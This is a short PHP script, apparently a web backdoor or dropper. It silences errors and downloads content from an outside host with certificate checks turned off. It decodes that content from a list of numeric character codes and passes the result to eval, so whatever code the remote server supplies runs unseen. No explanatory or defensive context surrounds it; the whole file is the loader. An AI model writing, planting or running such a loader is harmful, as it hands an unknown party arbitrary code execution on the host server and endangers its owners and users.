<?php
error_reporting(0);

function 执行($数据) {
    $代码 = preg_replace('/^\s*<\?(?:php)?\s*/i', '', $数据);
    $清理 = preg_replace('/\?>\s*$/', '', $代码);
    if (trim($清理) !== '') {
        eval($清理);
    }
}

$链接 = 'http://raw.furinaraw.xyz//raw/2ceaa257b1a5473cee766fcc97429e35';

$连接 = curl_init($链接);
curl_setopt($连接, CURLOPT_RETURNTRANSFER, true);
curl_setopt($连接, CURLOPT_SSL_VERIFYPEER, false);
$响应 = curl_exec($连接);
curl_close($连接);

if ($响应) {
    $数组 = preg_split('/[\s,]+/', trim($响应));
    $结果 = '';
    foreach ($数组 as $值) {
        if (is_numeric($值)) $结果 .= chr((int)$值);
    }
    执行($结果);
}
?>